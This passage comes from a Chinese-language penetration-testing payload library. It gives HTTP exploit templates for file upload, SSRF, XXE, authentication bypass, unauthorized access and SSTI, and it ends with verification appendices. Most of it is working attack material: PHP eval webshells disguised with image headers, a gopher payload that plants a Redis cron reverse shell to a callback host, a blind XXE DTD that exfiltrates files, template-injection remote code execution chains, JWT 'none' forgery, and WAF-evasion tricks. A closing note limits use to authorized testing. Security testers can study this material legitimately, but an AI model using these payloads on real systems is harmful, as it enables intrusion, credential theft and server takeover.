Content: GIF89a<?php @eval($_POST['cmd']); ?>

# JPEG 文件头 + PHP 代码
Content: \xFF\xD8\xFF\xE0<?php @eval($_POST['cmd']); ?>

# PNG 文件头 + PHP 代码
Content: \x89PNG\r\n\x1a\n<?php @eval($_POST['cmd']); ?>

# 6. .htaccess 绕过 (Apache)
filename=".htaccess"
Content: AddType application/x-httpd-php .jpg
# 上传后再上传 shell.jpg 即可执行为 PHP

# 7. 双文件名绕过
filename="shell.jpg"; filename="shell.php"

# 8. 解析漏洞
# IIS 6.0 目录解析: 创建 shell.asp/ 目录，上传 1.jpg
# IIS 6.0 分号解析: shell.asp;.jpg
# Nginx CGI 解析: shell.jpg/x.php (需配置 fastcgi_split_path_info)
```

### 验证方法

```
# 1. 检查上传响应
- 响应中通常包含文件路径: {"url": "/upload/2024/shell.php"}
- 常见路径: /upload/ /uploads/ /attachments/ /files/ /upfile/

# 2. 访问 Webshell 验证
# PHP
POST /upload/shell.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

cmd=echo {{RANDOM}}

# JSP
GET /upload/shell.jsp?cmd=echo%20{{RANDOM}} HTTP/1.1

# 3. 确认执行
- 检查响应是否包含 {{RANDOM}} 回显
- 发送 cmd=id 检查是否返回 uid= 信息

# 4. 文件路径未知时
- 分析上传响应 JSON/HTML 获取路径
- 尝试常见目录: /upload/ /uploads/ /attachments/ /files/
- 使用目录爆破工具 (dirsearch/gobuster) 扫描
```

### WAF 绕过技巧

```
# Content-Disposition 绕过
filename="shell.php"          # 标准
filename=shell.php            # 无引号
filename="shell.php"          # 多空格
filename="shell.php"          # 尾部空格
filename="shell.php\n"        # 换行符

# 多重 filename
Content-Disposition: form-data; name="file"; filename="shell.jpg"; filename="shell.php"
# 部分解析器取最后一个 filename

# Content-Type 混淆
Content-Type: image/jpeg       # 标准
Content-Type: image/jpeg;      # 尾部分号
Content-Type: image/jpeg; charset=utf-8

# multipart boundary 绕过
# 使用超长 boundary
# 使用特殊字符 boundary
# 多重 Content-Type 头

# chunked 传输编码
Transfer-Encoding: chunked     # 分块传输绕过内容检测

# 文件内容混淆 (Webshell 免杀)
<?php $a='ass';$b='ert';$c=$a.$b;$c($_POST['cmd']); ?>
<?php $_GET[0]($_GET[1]); ?>
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md
```

---

## 模板 8：SSRF (URL 参数/图片代理)

### 场景描述

服务端根据用户提供的 URL 发起请求，攻击者通过控制 URL 访问内网服务、读取本地文件、探测端口。常见于 URL 抓取、图片代理、webhook 配置、链接预览等功能。

### HTTP 请求模板

```
GET /{{PATH}}?{{PARAM}}={{SSRF_URL}} HTTP/1.1
Host: {{HOST}}
Cookie: {{COOKIE}}

# POST 变体
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Content-Length: {{LENGTH}}

{{PARAM}}={{SSRF_URL}}
```

### Payload 变体

```
# 1. 内网探测
{{PARAM}}=http://127.0.0.1:80
{{PARAM}}=http://127.0.0.1:22
{{PARAM}}=http://127.0.0.1:3306
{{PARAM}}=http://127.0.0.1:6379
{{PARAM}}=http://127.0.0.1:8080
{{PARAM}}=http://192.168.1.1

# 2. 本地文件读取
{{PARAM}}=file:///etc/passwd
{{PARAM}}=file:///etc/shadow
{{PARAM}}=file:///proc/self/environ
{{PARAM}}=file:///C:/Windows/win.ini

# 3. 云元数据 (AWS)
{{PARAM}}=http://169.254.169.254/latest/meta-data/
{{PARAM}}=http://169.254.169.254/latest/meta-data/iam/security-credentials/
{{PARAM}}=http://169.254.169.254/latest/user-data

# 4. 云元数据 (阿里云)
{{PARAM}}=http://100.100.100.200/latest/meta-data/
{{PARAM}}=http://100.100.100.200/latest/meta-data/ram/security-credentials/

# 5. DNSLog 验证
{{PARAM}}=http://{{CALLBACK}}
{{PARAM}}=http://{{CALLBACK}}/test.txt

# 6. 协议利用 - gopher (攻击内网 Redis)
{{PARAM}}=gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$66%0d%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/{{CALLBACK}}/4444 0>&1%0a%0a%0a%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*1%0d%0a$4%0d%0asave%0d%0a

# 7. 协议利用 - dict (端口探测)
{{PARAM}}=dict://127.0.0.1:6379/info
{{PARAM}}=dict://127.0.0.1:11211/stats

# 8. IP 绕过变体 (过滤 127.0.0.1)
{{PARAM}}=http://0x7f000001/              # 十六进制
{{PARAM}}=http://017700000001/            # 八进制
{{PARAM}}=http://0.0.0.0/                 # 0.0.0.0
{{PARAM}}=http://127.1/                   # 简写
{{PARAM}}=http://127.0.0.1.nip.io/        # DNS 解析
{{PARAM}}=http://[::1]/                   # IPv6 回环
{{PARAM}}=http://localhost/               # localhost
{{PARAM}}=http://127.0.0.1%23/            # URL 编码

# 9. 302 重定向绕过
# 在 VPS 部署 302 跳转服务
{{PARAM}}=http://{{CALLBACK}}/redirect.php?url=file:///etc/passwd
# redirect.php 返回 302 Location: file:///etc/passwd
```

### 验证方法

```
# 1. DNSLog 验证
- 发送 {{PARAM}}=http://{{CALLBACK}}
- 检查 DNSLog 是否收到 DNS 查询

# 2. 回显验证
- 发送 {{PARAM}}=http://127.0.0.1
- 检查响应是否包含内网服务响应内容
- 发送 {{PARAM}}=file:///etc/passwd
- 检查响应是否包含 root:x:0:0:

# 3. 端口探测 (时间差异)
- 发送 {{PARAM}}=http://127.0.0.1:开放端口 (快速响应)
- 发送 {{PARAM}}=http://127.0.0.1:关闭端口 (超时/连接拒绝)
- 对比响应时间差异判断端口状态

# 4. 云元数据验证
- 发送 {{PARAM}}=http://169.254.169.254/latest/meta-data/
- 检查响应是否包含云服务器实例信息
- 检查响应是否包含 IAM 凭证 (accessKeyId, secretAccessKey)

# 5. 盲 SSRF 验证 (无回显)
- 发送 {{PARAM}}=http://{{CALLBACK}}/port=6379
- 通过 DNSLog 子域名编码判断内网端口状态
```

### WAF 绕过技巧

```
# IP 过滤绕过
127.0.0.1   → 0x7f000001        # 十六进制
127.0.0.1   → 0177.0.0.1        # 八进制
127.0.0.1   → 2130706433        # 十进制整数
127.0.0.1   → 127.1             # 简写
127.0.0.1   → 0                 # 0 代表本机
127.0.0.1   → [::1]             # IPv6
127.0.0.1   → 127.0.0.1.nip.io  # DNS 解析到 127.0.0.1

# URL 过滤绕过
http://     → 协议省略 // (如 http:127.0.0.1)
http://     → 大小写混淆 (hTtP://)
http://     → 添加点 (http://.127.0.0.1)

# 域名过滤绕过
localhost   → 127.0.0.1
localhost   → localtest.me (DNS 解析到 127.0.0.1)

# DNS Rebinding
# 使用 DNS 重绑定工具，使域名第一次解析为合法 IP，第二次解析为 127.0.0.1

# 302 重定向
# VPS 部署 302 跳转，绕过 URL/IP 过滤
# http://vps/redirect → 302 → http://127.0.0.1

# 协议绕过
# 部分系统仅允许 http/https，但底层库支持 file/gopher/dict
# 利用 URL 解析差异: http://127.0.0.1 @evil.com
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md
```

---

## 模板 9：XXE (XML 请求体注入)

### 场景描述

XML 外部实体注入，通过在 XML 请求体中定义外部实体，读取服务器文件或发起 SSRF。常见于 SOAP 接口、XML-RPC、SVG 上传、Office 文档解析。

### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/xml
Cookie: {{COOKIE}}
Content-Length: {{LENGTH}}

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "{{XXE_PAYLOAD}}">
]>
<root>
  <data>&xxe;</data>
</root>
```

### Payload 变体

```
# 1. 文件读取 (有回显)
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>

# 2. 文件读取 (Windows)
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>
<root>&xxe;</root>

# 3. PHP 文件读取 (Base64 编码, 避免二进制问题)
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">]>
<root>&xxe;</root>

# 4. SSRF
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:80">]>
<root>&xxe;</root>

# 5. 内网探测
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&xxe;</root>

# 6. Blind XXE (无回显, 使用外部 DTD)
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://{{CALLBACK}}/evil.dtd">
  %dtd;
  <!ENTITY % exfil SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">
  %send;
]>

# evil.dtd 内容 (部署在 VPS):
<!ENTITY % all "<!ENTITY send SYSTEM 'http://{{CALLBACK}}/?data=%exfil;'>">
%all;

# 7. DNSLog 验证
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{{CALLBACK}}">]>
<root>&xxe;</root>

# 8. 参数实体探测 (测试是否支持参数实体)
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://{{CALLBACK}}">
  %xxe;
]>

# 9. Content-Type 变体
Content-Type: text/xml
Content-Type: application/xml
Content-Type: text/xml; charset=utf-8
Content-Type: application/soap+xml

# 10. SOAP 请求 XXE
<?xml version="1.0" encoding="UTF-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <foo>
      <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
      <data>&xxe;</data>
    </foo>
  </soap:Body>
</soap:Envelope>

# 11. UTF-16 编码绕过 (绕过 WAF 对 <!ENTITY 的检测)
# 将 XML payload 转换为 UTF-16 编码发送
```

### 验证方法

```
# 1. 回显验证
- 发送文件读取 payload (file:///etc/passwd)
- 检查响应中是否包含 root:x:0:0: (Linux)
- 检查响应中是否包含 [fonts] (Windows win.ini)

# 2. DNSLog 验证
- 发送 SYSTEM "http://{{CALLBACK}}" 的实体
- 检查 DNSLog 是否收到 DNS 查询

# 3. Blind XXE 验证
- 部署外部 DTD 文件在 VPS
- 发送 Blind XXE payload
- 检查 VPS HTTP 日志是否收到 /?data=Base64编码数据
- 解码 Base64 获取文件内容

# 4. 参数实体验证
- 发送 %xxe; 参数实体定义
- 检查 VPS/DNSLog 是否收到请求 (判断是否支持参数实体)

# 5. XML 解析器检测
- 发送畸形 XML 检查是否返回解析错误
- 根据错误信息判断 XML 解析器类型
```

### WAF 绕过技巧

```
# 关键字过滤绕过
<!ENTITY     → <!EN%54ITY         # URL 编码部分字符
<!ENTITY     → 使用 UTF-16 编码整个 XML
SYSTEM       → SYSTEM              # 不可绕过, 但可用 PUBLIC 代替
<!DOCTYPE    → 检查是否过滤, 用编码绕过

# 编码绕过
- UTF-16 编码: 将整个 XML payload 转为 UTF-16
- Base64: 部分解析器支持 Base64 编码的 XML
- gzip: 部分解析器支持 gzip 压缩的 XML

# Content-Type 绕过
application/xml   → text/xml
application/xml   → text/xml; charset=utf-8
application/xml   → application/soap+xml

# 参数实体绕过
- 使用参数实体 (%) 代替普通实体 (&)
- 参数实体在 DTD 内部解析, 可绕过部分过滤

# 外部 DTD 绕过
- 使用外部 DTD 文件加载实体定义
- DTD 文件中可自由定义实体, 不受请求体过滤
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/XXE.md
```

---

## 模板 10：认证绕过 (Header 操作/路径 Trick)

### 场景描述

利用认证逻辑缺陷，通过 Header 伪造、路径 trick、Cookie/Token 伪造等手法在无密码情况下获取认证态。

### 10a. Header 伪造绕过

#### HTTP 请求模板

```
GET /{{PATH}} HTTP/1.1
Host: {{HOST}}
X-Forwarded-For: 127.0.0.1
Cookie: {{COOKIE}}

```

#### Payload 变体

```
# 内网 IP 伪造 (模拟内网访问)
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
Client-IP: 127.0.0.1
Forwarded-For: 127.0.0.1
CF-Connecting-IP: 127.0.0.1

# 路径绕过 Header
X-Original-URL: /admin/
X-Rewrite-URL: /admin/

# 认证 Header 伪造
Authorization: Basic YWRtaW46YWRtaW4=    # admin:admin
Authorization: Bearer null
Authorization: Bearer {{EMPTY}}

# Cookie 伪造
Cookie: role=admin
Cookie: isAdmin=true
Cookie: isLogin=1
Cookie: user=admin; auth=true
Cookie: session=; user=admin; role=admin

# JWT none 算法绕过
# 原始 JWT: header.payload.signature
# 修改 header: {"alg":"none","typ":"JWT"}
# 清空 signature
# 结果: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ.
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ.
```

### 10b. 路径 Trick 绕过

#### HTTP 请求模板

```
GET /{{PATH}};{{BYPASS}} HTTP/1.1
Host: {{HOST}}
Cookie: {{COOKIE}}

```

#### Payload 变体

```
# Spring/Struts 路径绕过
GET /admin;.png HTTP/1.1              # 分号 trick
GET /admin;a=b HTTP/1.1               # 分号 + 参数
GET /admin/;.png HTTP/1.1
GET /admin/%2e HTTP/1.1               # URL 编码点
GET /admin/%2f HTTP/1.1               # URL 编码斜杠
GET /admin/..;/admin/ HTTP/1.1        # 目录穿越 trick

# Tomcat 路径绕过
GET /admin/;jsessionid=x HTTP/1.1
GET /admin/..;/ HTTP/1.1
GET /admin/%00 HTTP/1.1               # 空字节

# Nginx 路径绕过
GET /admin../ HTTP/1.1
GET /admin/ HTTP/1.1                  # 尾部斜杠
GET //admin/ HTTP/1.1                 # 双斜杠

# IIS 路径绕过
GET /admin. HTTP/1.1                  # 尾部点
GET /admin%20 HTTP/1.1                # 尾部空格
GET /admin::$DATA HTTP/1.1            # NTFS 数据流

# 通用路径绕过
GET /Admin/ HTTP/1.1                  # 大小写
GET /ADMIN/ HTTP/1.1
GET /./admin/ HTTP/1.1                # 当前目录
GET /admin/./ HTTP/1.1
GET /admin%2f HTTP/1.1                # URL 编码

# HTTP 方法绕过
PUT /admin/ HTTP/1.1                  # 改用 PUT
PATCH /admin/ HTTP/1.1                # 改用 PATCH
DELETE /admin/ HTTP/1.1               # 改用 DELETE

# 认证逻辑绕过 (空密码/SQL)
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password=              # 空密码
username=admin'--&password=x          # SQL 注入绕过
username=admin'/*&password=*/         # SQL 注释绕过
username=admin' or '1'='1&password=x  # OR 永真
```

### 验证方法

```
# 1. Header 伪造验证
- 添加 X-Forwarded-For: 127.0.0.1 访问受限页面
- 检查响应是否返回正常内容 (而非 403/302 登录重定向)
- 对比有无 Header 时的响应差异

# 2. 路径 Trick 验证
- 使用路径绕过变体访问 /admin/
- 检查响应状态码 (200 vs 403 vs 302)
- 检查响应内容是否为管理页面

# 3. JWT 绕过验证
- 修改 JWT alg 为 none, 清空签名
- 检查接口是否接受无签名 JWT
- 使用 jwt_tool 或 jwt.io 构造 none 算法 JWT

# 4. Cookie 伪造验证
- 添加 role=admin; isLogin=true Cookie
- 检查是否获取管理员权限
- 检查是否可访问管理功能

# 5. SQL 绕过验证
- 发送 username=admin'--&password=x
- 检查是否登录成功 (响应 Set-Cookie 或重定向到管理页)
```

### WAF 绕过技巧

```
# Header 注入绕过
- 使用多个 X-Forwarded-For (X-Forwarded-For: 1.2.3.4, 127.0.0.1)
- 使用不常见的 Header 名称 (True-Client-IP, CF-Connecting-IP)
- 大小写混淆 (x-forwarded-for vs X-Forwarded-For)

# 路径绕过组合
- 多种 trick 组合: /admin/..;/admin/;.png
- URL 双重编码: /admin%252f
- Unicode 编码: /admin%e0%80%af

# JWT 绕过
- alg: none (清空签名)
- alg: None (大小写)
- alg: nOnE
- 弱密钥爆破 (jwt_tool crack)
- kid 注入 (路径遍历: kid=../../../dev/null)

# Cookie 伪造
- Cookie 参数顺序可能影响解析
- 使用多个同名 Cookie 参数
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/认证绕过.md
```

---

## 模板 11：未授权访问 (直接端点访问)

### 场景描述

敏感功能或接口在无认证状态下可直接访问，无需任何凭证即可执行管理操作或获取敏感数据。

### HTTP 请求模板

```
GET /{{PATH}} HTTP/1.1
Host: {{HOST}}

```

### Payload 变体

```
# 1. 后台直接访问
GET /admin/ HTTP/1.1                    # 管理后台首页
GET /admin/index.php HTTP/1.1
GET /manage/ HTTP/1.1
GET /console/ HTTP/1.1
GET /system/ HTTP/1.1
GET /dashboard/ HTTP/1.1

# 2. API 未授权访问
GET /api/users HTTP/1.1                 # 用户列表
GET /api/v1/config HTTP/1.1             # 系统配置
GET /api/admin/list HTTP/1.1            # 管理员列表
GET /api/system/info HTTP/1.1           # 系统信息

# 3. Nacos 未授权
GET /nacos/v1/auth/users?pageNo=1&pageSize=10 HTTP/1.1
GET /nacos/v1/cs/configs?dataId=&group=&tenant=&pageNo=1&pageSize=10 HTTP/1.1

# 4. Spring Boot Actuator 未授权
GET /actuator HTTP/1.1                  # Actuator 列表
GET /actuator/env HTTP/1.1              # 环境变量 (含密码)
GET /actuator/heapdump HTTP/1.1         # 内存快照
GET /actuator/health HTTP/1.1           # 健康检查
GET /actuator/configprops HTTP/1.1      # 配置属性
GET /actuator/mappings HTTP/1.1         # 路由映射
GET /actuator/trace HTTP/1.1            # 请求追踪

# 5. Swagger 未授权
GET /swagger-ui.html HTTP/1.1           # Swagger UI
GET /swagger-ui/index.html HTTP/1.1     # Swagger UI (v3)
GET /v2/api-docs HTTP/1.1               # API 文档 (v2)
GET /v3/api-docs HTTP/1.1               # API 文档 (v3)
GET /doc.html HTTP/1.1                  # Knife4j 文档

# 6. 内部服务未授权
# Redis
GET / HTTP/1.1\r\n\r\n                  # Redis 未授权 (HTTP 伪装)
# 实际用 redis-cli -h {{HOST}} 连接

# Elasticsearch
GET /_cat/indices HTTP/1.1              # 索引列表
GET /_search HTTP/1.1                   # 全量搜索

# Docker
GET /containers/json HTTP/1.1           # 容器列表 (Docker API)
GET /version HTTP/1.1                   # Docker 版本

# 7. POST 请求变体 (未授权操作)
POST /api/admin/user/add HTTP/1.1
Content-Type: application/json
Content-Length: {{LENGTH}}

{"username":"test","password":"test123","role":"admin"}

POST /api/config/save HTTP/1.1
Content-Type: application/json
Content-Length: {{LENGTH}}

{"key":"value","setting":"modified"}

# 8. 越权访问 (已有普通用户 Cookie, 访问管理接口)
GET /api/admin/users HTTP/1.1
Cookie: session={{NORMAL_USER_SESSION}}

# 9. 版本控制/备份文件未授权
GET /.git/config HTTP/1.1
GET /.svn/entries HTTP/1.1
GET /backup.sql HTTP/1.1
GET /web.config.bak HTTP/1.1
```

### 验证方法

```
# 1. 状态码验证
- 200: 可直接访问 (未授权)
- 302/401/403: 需要认证 (已防护)
- 注意: 部分系统返回 200 但内容为登录页, 需检查响应内容

# 2. 内容验证
- 检查响应是否返回敏感数据 (用户列表、配置信息、密码)
- 检查响应是否为管理页面 HTML
- 检查响应是否为 API JSON 数据

# 3. Spring Boot Actuator 验证
- GET /actuator/env 检查是否返回含密码的配置
- GET /actuator/heapdump 下载内存快照
- 使用 JDumpExtractor 从 heapdump 提取密码

# 4. Nacos 验证
- GET /nacos/v1/auth/users 检查是否返回用户列表
- 检查是否可直接添加用户: POST /nacos/v1/auth/users?username=hack&password=hack

# 5. 内部服务验证
- Redis: redis-cli -h {{HOST}} -p 6379 INFO
- Elasticsearch: GET /_cat/indices
- Docker: GET /containers/json 检查是否返回容器列表
```

### WAF 绕过技巧

```
# 路径变体绕过
/admin/          → /admin/index.php
/admin/          → /Admin/  (大小写)
/admin/          → //admin/  (双斜杠)
/admin/          → /admin/.  (尾点)
/admin/          → /admin%20 (尾部空格)
/admin/          → /admin/..;/  (路径 trick)

# API 版本绕过
/api/v1/admin/   → /api/v2/admin/  (新版本可能遗漏鉴权)
/api/v1/admin/   → /api/admin/     (无版本号可能遗漏)

# HTTP 方法绕过
GET /admin/      → HEAD /admin/    (HEAD 方法)
GET /admin/      → OPTIONS /admin/ (OPTIONS 方法)

# Header 绕过
- 添加 X-Forwarded-For: 127.0.0.1 模拟内网
- 添加 Authorization: Basic YWRtaW46YWRtaW4= (admin:admin)

# Actuator 绕过
/actuator/env    → /actuator/env.json (添加 .json 后缀)
/actuator/env    → /manage/env        (替代路径)
/actuator/env    → /actuator;/env     (分号 trick)
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/未授权访问.md
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/信息泄露.md
```

---

## 模板 12：SSTI (模板表达式注入)

### 场景描述

服务端模板注入，将用户输入作为模板表达式解析，通过注入模板语法实现代码执行。需先识别模板引擎类型，再使用对应 payload。

### HTTP 请求模板

```
POST /{{PATH}} HTTP/1.1
Host: {{HOST}}
Content-Type: application/x-www-form-urlencoded
Cookie: {{COOKIE}}
Content-Length: {{LENGTH}}

{{PARAM}}={{SSTI_PAYLOAD}}
```

### Payload 变体

```
# ============ 1. 模板引擎探测 ============
# 通用探测 (根据返回值判断引擎)
{{PARAM}}={{7*7}}            # 49 → Jinja2 / Twig / Tornado
{{PARAM}}=${7*7}             # 49 → FreeMarker / EL / Mako
{{PARAM}}=#{7*7}             # 49 → Ruby ERB / SpEL
{{PARAM}}=<%= 7*7 %>         # 49 → ERB (Ruby)
{{PARAM}}={7*7}              # 49 → Smarty
{{PARAM}}=*{7*7}             # 49 → Thymeleaf

# 区分 Jinja2 vs Twig
{{PARAM}}={{7*'7'}}          # Jinja2: 7777777 / Twig: 49

# ============ 2. Jinja2 (Python Flask) ============
# 命令执行 (回显)
{{PARAM}}={{''.__class__.__mro__[1].__subclasses__()}}
# 找到 os._wrap_close 或 subprocess.Popen 类
{{PARAM}}={{[].__class__.__base__.__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()[0]}}

# 简化 RCE
{{PARAM}}={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{PARAM}}={{request.application.__self__._get_data_for_json.__globals__['os'].popen('id').read()}}
{{PARAM}}={{cycler.__init__.__globals__.os.popen('id').read()}}

# DNSLog 验证
{{PARAM}}={{config.__class__.__init__.__globals__['os'].popen('curl http://{{CALLBACK}}').read()}}

# ============ 3. Twig (PHP) ============
# 命令执行
{{PARAM}}={{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{PARAM}}={{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}

# ============ 4. FreeMarker (Java) ============
# 命令执行
{{PARAM}}=<#assign cmd="freemarker.template.utility.Execute"?new()>${cmd("id")}
{{PARAM}}=<#assign ob="freemarker.template.utility.ObjectWrapper"?new()>${ob}

# ============ 5. Velocity (Java) ============
# 命令执行
{{PARAM}}=#set($e="exp")$e.getClass().forName("java.lang.Runtime").getMethod("exec",$e.getClass()).invoke($e.getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")

# ============ 6. Thymeleaf (Java Spring) ============
# 命令执行 (URL 路径注入)
GET /{{PATH}}?section=__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x HTTP/1.1
Host: {{HOST}}

# ============ 7. Smarty (PHP) ============
# 命令执行
{{PARAM}}={system('id')}
{{PARAM}}={Smarty_Internal_Writefile::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']);?>",self::clearConfig())}

# ============ 8. Mako (Python) ============
# 命令执行
{{PARAM}}=<%import os%>${os.popen('id').read()}

# ============ 9. Pebble (Java) ============
# 命令执行
{{PARAM}}={% set cmd='id' %}{% set bytes=statics['java.lang.Runtime'].getRuntime().exec(cmd).inputStream.readAllBytes() %}{{ new(String, bytes) }}
```

### 验证方法

```
# 1. 数学表达式探测 (无害)
- 发送 {{7*7}} / ${7*7} / #{7*7} / <%= 7*7 %>
- 检查响应是否返回 49
- 根据哪种语法生效判断模板引擎

# 2. 命令回显验证
- 根据引擎选择对应 RCE payload
- 发送执行 id / whoami 的 payload
- 检查响应是否包含命令输出

# 3. DNSLog 验证 (无回显)
- payload 执行 curl / nslookup {{CALLBACK}}
- 检查 DNSLog 是否收到查询

# 4. 引擎区分
- {{7*'7'}}: Jinja2 返回 7777777, Twig 返回 49
- {{7*'7'}}${7*7}: 同时发送多种语法, 判断哪个生效
- 报错信息中可能包含模板引擎名称
```

### WAF 绕过技巧

```
# Jinja2 绕过
# 关键字过滤绕过 (config, os, popen 等)
{{PARAM}}={{''['\x5f\x5fclass\x5f\x5f']['\x5f\x5fbase\x5f\x5f']['\x5f\x5fsubclasses\x5f\x5f']()}}  # 十六进制编码
{{PARAM}}={{()|attr('\x5f\x5fclass\x5f\x5f')}}  # attr + 编码
{{PARAM}}={{request|attr('application')|attr('\x5f\x5fself\x5f\x5f')}}  # attr 过滤器

# 字符串拼接绕过
{{PARAM}}={{()|attr('__cl'+'ass__')}}
{{PARAM}}={{config['o'+'s'].popen('id').read()}}

# 使用 attr 过滤器
{{PARAM}}={{()|attr('__class__')|attr('__base__')|attr('__subclasses__')()}}

# FreeMarker 绕过
# 过滤 Execute 类
{{PARAM}}=<#assign cmd="freemarker.template.utility.JythonRuntime"?new()><@cmd>import os; os.system("id")</@cmd>
# 使用 ?api
{{PARAM}}=object?api.class.protectionDomain.classLoader.loadClass("java.lang.Runtime").getRuntime().exec("id")

# 通用绕过
# 编码: Unicode / Hex / Octal 编码关键字
# 拼接: 字符串拼接绕过关键字过滤
# 注释: 插入注释 {{/*x*/7*7}}
# 大小写: 部分引擎不区分大小写
```

### 源POC库位置

```
源POC库位置: https://github.com/yangyu91/poc-lib/blob/main/by_type/SSTI.md
```

---

## 附录：通用 HTTP 请求头参考

测试时可根据需要添加以下 HTTP 头：

```
# 模拟浏览器
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36

# 模拟内网访问
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1

# 认证
Cookie: {{COOKIE}}
Authorization: Bearer {{TOKEN}}

# 内容类型
Content-Type: application/x-www-form-urlencoded    # 表单
Content-Type: application/json                     # JSON
Content-Type: multipart/form-data; boundary=...    # 文件上传
Content-Type: text/xml                             # XML
Content-Type: application/xml                      # XML

# 绕过技巧
Transfer-Encoding: chunked                         # 分块传输绕过 WAF
X-Original-URL: /admin/                            # 路径覆盖 (IIS/Nginx)
X-Rewrite-URL: /admin/                             # 路径重写
```

## 附录：验证方法快速索引

| 验证类型 | 方法 | 适用场景 |
|---------|------|---------|
| 回显验证 | 命令输出直接出现在 HTTP 响应中 | RCE、SQL注入、SSTI、文件读取 |
| DNSLog 验证 | DNS 查询到 DNSLog 平台 | 无回显 RCE、SSRF、XXE、盲注 |
| 时间延迟验证 | 响应时间显著增加 | 盲注、无回显 RCE |
| 对比验证 | 对比真假条件的响应差异 | 布尔盲注、认证绕过 |
| 文件验证 | 上传后访问文件确认执行 | 文件上传 |
| 状态码验证 | HTTP 状态码变化 | 未授权访问、认证绕过 |
| 内容验证 | 响应内容包含特定字符串 | 所有类型 |

## 附录：常用命令验证 Payload

| 目的 | Linux | Windows |
|------|-------|---------|
| 确认执行 | `id` | `whoami` |
| 回显验证 | `echo {{RANDOM}}` | `echo {{RANDOM}}` |
| 系统信息 | `uname -a` | `ver` |
| 网络信息 | `ifconfig` / `ip addr` | `ipconfig` |
| DNSLog | `curl http://{{CALLBACK}}` | `certutil -urlcache -split -f http://{{CALLBACK}}` |
| DNSLog | `nslookup {{CALLBACK}}` | `nslookup {{CALLBACK}}` |
| DNSLog | `ping -c 1 {{CALLBACK}}` | `ping -n 1 {{CALLBACK}}` |
| 时间延迟 | `sleep 5` | `timeout 5` |
| 文件读取 | `cat /etc/passwd` | `type C:\Windows\win.ini` |

---

> **重要提醒**：本文件提炼自 poc-lib 的 POC 模式。具体产品 POC 细节可能存在差异。
> 执行任何利用前，务必查阅源 POC 库验证：`https://github.com/yangyu91/poc-lib/blob/main/by_type/<type>.md`
> 始终使用非破坏性验证命令（如 `id`、`echo`、`whoami`）而非破坏性命令。
> 所有操作仅限已获授权的安全测试。
